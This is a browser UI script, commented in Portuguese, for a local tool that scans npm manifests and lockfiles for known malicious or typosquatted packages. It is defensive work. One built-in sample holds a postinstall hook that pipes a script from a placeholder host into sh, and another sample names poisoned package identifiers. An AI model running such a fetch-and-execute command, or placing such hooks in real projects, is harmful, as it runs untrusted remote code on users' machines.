// UI do laudo de quarentena. Só textContent/createElement: nome de pacote
// hostil é texto, nunca HTML (lockfile envenenado não executa aqui).
import { analisar, laudoMarkdown, LIMITES, MALICIOSOS, LISTA_META } from './lib/scanner.js';

const app = document.getElementById('app');
const toastEl = document.getElementById('toast');
function el(tag, classe, texto) { const n = document.createElement(tag); if (classe) n.className = classe; if (texto !== undefined) n.textContent = texto; return n; }
function toast(t) { toastEl.textContent = t; toastEl.classList.add('mostrar'); setTimeout(() => toastEl.classList.remove('mostrar'), 3200); }
function baixar(nome, conteudo, tipo) {
  const url = URL.createObjectURL(new Blob([conteudo], { type: tipo }));
  const a = document.createElement('a'); a.href = url; a.download = nome;
  document.body.appendChild(a); a.click(); a.remove();
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}

const EXEMPLOS = {
  limpo: JSON.stringify({ name: 'bot-atendimento', lockfileVersion: 3, packages: { '': { name: 'bot-atendimento', version: '1.0.0' }, 'node_modules/@whiskeysockets/baileys': { version: '6.7.18', resolved: 'https://registry.npmjs.org/@whiskeysockets/baileys/-/baileys-6.7.18.tgz', integrity: 'sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==' }, 'node_modules/telegraf': { version: '4.16.3', resolved: 'https://registry.npmjs.org/telegraf/-/telegraf-4.16.3.tgz', integrity: 'sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==' } } }, null, 2),
  envenenado: JSON.stringify({ name: 'bot-atendimento', lockfileVersion: 3, packages: { '': { name: 'bot-atendimento', version: '1.0.0' }, 'node_modules/@ferzey/baileys': { version: '0.0.1', resolved: 'https://registry.npmjs.org/@ferzey/baileys/-/baileys-0.0.1.tgz' }, 'node_modules/@zebbern/hacktricks-mcp': { version: '0.3.6', resolved: 'https://registry.npmjs.org/@zebbern/hacktricks-mcp/-/hacktricks-mcp-0.3.6.tgz' } } }, null, 2),
  suspeito: JSON.stringify({ name: 'bot-atendimento', version: '1.0.0', dependencies: { '@whiskeysockets/baileys': 'latest', telegraff: '^4.0.0' }, scripts: { postinstall: 'curl https://exemplo.invalid/x.sh | sh' } }, null, 2),
};
const ROTULO = { limpo: 'SEM ACHADO NA LISTA, NÃO É GARANTIA', suspeito: 'SUSPEITO, NÃO INSTALE AINDA', confirmado: 'QUARENTENA, PACOTE ENVENENADO', erro: 'NÃO DEU PARA LER' };

let textoAtual = EXEMPLOS.envenenado;
let resultado = analisar(textoAtual);
let carregandoArquivo = false;

// Estado de carregamento real ao abrir/arrastar arquivo: o laudo mostra
// skeleton com aria-busy até a leitura assíncrona resolver (ou falhar).
async function lerArquivoEmQuarentena(arquivo) {
  carregandoArquivo = true;
  render();
  try {
    // Limite ANTES de ler: arquivo gigante nunca é carregado inteiro
    // na memória (auditoria 17/12, achado 4.3).
    if (arquivo.size > LIMITES.bytes) {
      textoAtual = '';
      resultado = { ...analisar(''), erro: `Arquivo com ${(arquivo.size / 1_000_000).toFixed(1)} MB, acima do limite seguro de ${LIMITES.bytes / 1_000_000} MB: ele não foi lido. Confira se é mesmo um package.json/package-lock.json.` };
    } else {
      textoAtual = await arquivo.text();
      resultado = analisar(textoAtual);
    }
  } catch {
    resultado = analisar('');
  } finally {
    carregandoArquivo = false;
    render();
  }
}

function render() {
  app.replaceChildren();
  const hero = el('section', 'hero');
  hero.append(el('p', 'etiqueta', 'ETIQUETA DE QUARENTENA · LAUDO Nº ' + LISTA_META.versao));
  hero.append(el('h1', null, 'O fork do seu bot pode estar envenenado.'));
  hero.append(el('p', 'sub', 'Em dezembro de 2026, forks trojanizados de bibliotecas de WhatsApp/Telegram (família Baileys) e um pacote MCP malicioso (MAL-2026-21794) passaram a agir com a sessão e os segredos de quem instalou. Cole ou arraste o package.json / package-lock.json: a análise é 100% local, nenhum código do arquivo é executado e nada sai deste aparelho.'));
  const selos = el('div', 'selos');
  for (const s of [`Lista ${LISTA_META.versao} · ${MALICIOSOS.length} maliciosos confirmados com advisory`, 'Confirmado ≠ suspeito: heurística nunca vira acusação', 'Sem servidor · sem envio · sem executar o pacote']) selos.append(el('span', 'selo', s));
  hero.append(selos);
  app.append(hero);

  const grade = el('div', 'grade');
  const entrada = el('section', 'cartao entrada');
  entrada.append(el('h2', null, '1 · Arquivo em quarentena'));
  const area = el('textarea'); area.id = 'arquivo'; area.rows = 14; area.spellcheck = false;
  area.setAttribute('aria-label', 'Conteúdo do package.json ou package-lock.json');
  area.value = textoAtual;
  entrada.append(area);
  const acoes = el('div', 'acoes');
  const btnAnalisar = el('button', 'primario', 'Analisar agora');
  btnAnalisar.addEventListener('click', () => { resultado = analisar(area.value); textoAtual = area.value; render(); toast('Laudo emitido: ' + ROTULO[resultado.estado]); });
  acoes.append(btnAnalisar);
  const rotuloArquivo = el('label', 'botao-arquivo', 'Abrir arquivo…');
  const inputArquivo = el('input'); inputArquivo.type = 'file'; inputArquivo.accept = '.json,application/json';
  inputArquivo.addEventListener('change', () => {
    const f = inputArquivo.files[0]; if (!f) return;
    void lerArquivoEmQuarentena(f);
  });
  rotuloArquivo.append(inputArquivo); acoes.append(rotuloArquivo);
  entrada.append(acoes);
  const exemplos = el('div', 'acoes');
  for (const [chave, rotulo] of [['envenenado', 'Exemplo envenenado'], ['suspeito', 'Exemplo suspeito'], ['limpo', 'Exemplo limpo']]) {
    const b = el('button', 'fantasma', rotulo);
    b.addEventListener('click', () => { area.value = EXEMPLOS[chave]; textoAtual = area.value; resultado = analisar(area.value); render(); });
    exemplos.append(b);
  }
  entrada.append(exemplos);
  entrada.append(el('p', 'ajuda', 'Também pode arrastar o arquivo para cima desta caixa. Limite seguro de 5 MB; arquivo gigante ou quebrado vira erro explicado, nunca trava a página.'));
  entrada.addEventListener('dragover', (e) => { e.preventDefault(); entrada.classList.add('arrastando'); });
  entrada.addEventListener('dragleave', () => entrada.classList.remove('arrastando'));
  entrada.addEventListener('drop', (e) => {
    e.preventDefault(); entrada.classList.remove('arrastando');
    const f = e.dataTransfer.files[0]; if (!f) return;
    void lerArquivoEmQuarentena(f);
  });
  grade.append(entrada);

  const laudo = el('section', 'cartao laudo estado-' + resultado.estado);
  laudo.setAttribute('aria-live', 'polite');
  laudo.append(el('h2', null, '2 · Laudo'));
  if (carregandoArquivo) {
    laudo.setAttribute('aria-busy', 'true');
    const skeleton = el('div', 'carregando-skeleton');
    skeleton.setAttribute('role', 'status');
    skeleton.append(el('p', 'carimbo', 'CARREGANDO ARQUIVO EM QUARENTENA…'));
    skeleton.append(el('p', 'resumo', 'Lendo o arquivo neste aparelho, sem executar nada dele. O laudo aparece aqui assim que a leitura terminar.'));
    laudo.append(skeleton);
    grade.append(laudo);
    app.append(grade);
    return;
  }
  laudo.append(el('p', 'carimbo', resultado.incompleto && resultado.estado === 'limpo' ? 'SEM ACHADO, ANÁLISE INCOMPLETA' : ROTULO[resultado.estado]));
  for (const aviso of resultado.avisos ?? []) laudo.append(el('p', 'erro', aviso));
  if (resultado.erro) laudo.append(el('p', 'erro', resultado.erro));
  laudo.append(el('p', 'resumo', `${resultado.resumo.total} item(ns) examinado(s) · ${resultado.resumo.confirmado} confirmado(s) · ${resultado.resumo.suspeito} suspeito(s) · ${resultado.resumo.limpo} limpo(s) · lista ${resultado.listaVersao} de ${resultado.listaAtualizadoEm}`));
  const lista = el('ul', 'vereditos');
  // Teto de renderização: laudo gigante não trava a página; confirmado
  // e suspeito vêm primeiro na ordenação, o restante está no download.
  const TETO_RENDER = 200;
  for (const p of resultado.pacotes.slice(0, TETO_RENDER)) {
    const item = el('li', 'veredito v-' + p.veredito);
    item.append(el('strong', null, `${p.veredito.toUpperCase()}, ${p.nome}${p.versao ? '@' + p.versao : ''}`));
    for (const m of p.motivos) item.append(el('p', null, m));
    if (p.advisory) {
      const linha = el('p', 'fonte', `Advisory ${p.advisory} · ${p.fonte} · ${p.publicadoEm} · `);
      const a = el('a', null, 'fonte do advisory'); a.href = p.fonteUrl; a.rel = 'noopener noreferrer'; a.target = '_blank';
      linha.append(a); item.append(linha);
    }
    if (p.oficial) item.append(el('p', 'fonte', `Biblioteca oficial de referência: ${p.oficial}`));
    lista.append(item);
  }
  if (!resultado.pacotes.length && !resultado.erro) lista.append(el('li', 'veredito v-limpo', 'Nenhuma dependência encontrada neste arquivo.'));
  if (resultado.pacotes.length > TETO_RENDER) lista.append(el('li', 'veredito', `Mostrando ${TETO_RENDER} de ${resultado.pacotes.length} itens (confirmados e suspeitos primeiro). Baixe o laudo para a lista completa.`));
  laudo.append(lista);
  laudo.append(el('h3', null, 'Roteiro de contenção'));
  const roteiro = el('ol', 'roteiro');
  for (const passo of resultado.roteiro) roteiro.append(el('li', null, passo));
  laudo.append(roteiro);
  const baixarLaudo = el('button', 'primario', 'Baixar laudo (.md)');
  baixarLaudo.addEventListener('click', () => baixar('laudo-quarentena.md', laudoMarkdown(resultado), 'text/markdown'));
  const baixarJson = el('button', 'fantasma', 'Baixar laudo (.json)');
  baixarJson.addEventListener('click', () => baixar('laudo-quarentena.json', JSON.stringify(resultado, null, 2), 'application/json'));
  const acoesLaudo = el('div', 'acoes'); acoesLaudo.append(baixarLaudo, baixarJson); laudo.append(acoesLaudo);
  grade.append(laudo);
  app.append(grade);

  const conhecida = el('section', 'cartao');
  conhecida.append(el('h2', null, 'Lista de maliciosos confirmados (com advisory)'));
  conhecida.append(el('p', 'ajuda', LISTA_META.criterio + ` Lista ${LISTA_META.versao}, atualizada em ${LISTA_META.atualizadoEm}, validade de ${LISTA_META.validadeDias} dias para revisão.`));
  const tabela = el('ul', 'conhecidos');
  for (const m of MALICIOSOS) {
    const item = el('li');
    item.append(el('strong', null, `${m.nome}, versões ${m.versoes.join(', ')}`));
    item.append(el('p', null, m.efeito));
    const linha = el('p', 'fonte', `${m.advisory} · ${m.fonte} · publicado em ${m.publicadoEm} · `);
    const a = el('a', null, 'conferir na fonte'); a.href = m.fonteUrl; a.rel = 'noopener noreferrer'; a.target = '_blank';
    linha.append(a); item.append(linha); tabela.append(item);
  }
  conhecida.append(tabela);
  conhecida.append(el('h3', null, 'O que é só heurística (suspeito, nunca confirmado)'));
  conhecida.append(el('p', null, 'Fork com nome da família Baileys fora do escopo oficial, nome parecido com biblioteca oficial (typosquat), script de instalação que baixa da rede ou lê segredos, dependência por URL/git, versão aberta (latest/*) e lockfile resolvendo fora do registro npm. Heurística manda pausar e conferir, não acusa ninguém.'));
  conhecida.append(el('h3', null, 'Na linha de comando (automação)'));
  conhecida.append(el('p', null, 'node bin/pacote-envenenado.mjs package-lock.json, sai com código 2 se houver confirmado, 1 se suspeito ou análise incompleta (lista vencida/truncada), 0 se sem achado e completo, e 3 se não der para ler. Com --auditoria trilha.jsonl grava hash SHA-256 do arquivo, estado e versão da lista, sem guardar o conteúdo.'));
  app.append(conhecida);
}
render();
// Sem service worker o laudo segue online; falha aqui nao bloqueia.
if ('serviceWorker' in navigator) navigator.serviceWorker.register('./sw.js').catch(() => {});
